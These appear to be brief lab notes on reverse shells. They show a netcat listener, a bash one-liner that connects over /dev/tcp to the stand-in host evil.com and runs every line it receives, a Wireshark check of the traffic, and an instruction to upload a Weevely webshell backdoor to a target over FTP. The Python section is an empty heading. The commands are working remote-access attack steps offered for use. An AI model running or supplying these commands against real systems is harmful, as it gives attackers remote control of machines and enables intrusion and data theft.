### Bash Reverse Shell

Source: [Here](https://www.gnucitizen.org/blog/reverse-shell-with-bash/)

Step 1: Start a listener on the host box, in this case Kali

> nc -nlvp 4449

Step 2: Connect to your host box from the target server

> $ exec 5<>/dev/tcp/evil.com/8080
> 
> $ cat <&5 | while read line; do $line 2>&5 >&5; done

Step 3: On your host box, test a few commands underneath the listener. It should be executing on the target box and returning input to your host box

***

### Wireshark Traffic 

![image](https://user-images.githubusercontent.com/71235453/205957970-cdf47eba-ed41-4f35-afe2-b0637670c92f.png)

Follow the TCP stream of a packet between the target and host box

*** 

### Reverse Shell Pippin

Using Weevely ([Here's](https://github.com/5huckle/OFFICIALTECHJOURNAL/wiki/Weevely-Webshells) a reference), generate a weevely backdoor and upload it to the target server via FTP

> ftp -i 10.0.5.25

*** 

### Python Reverse Shell



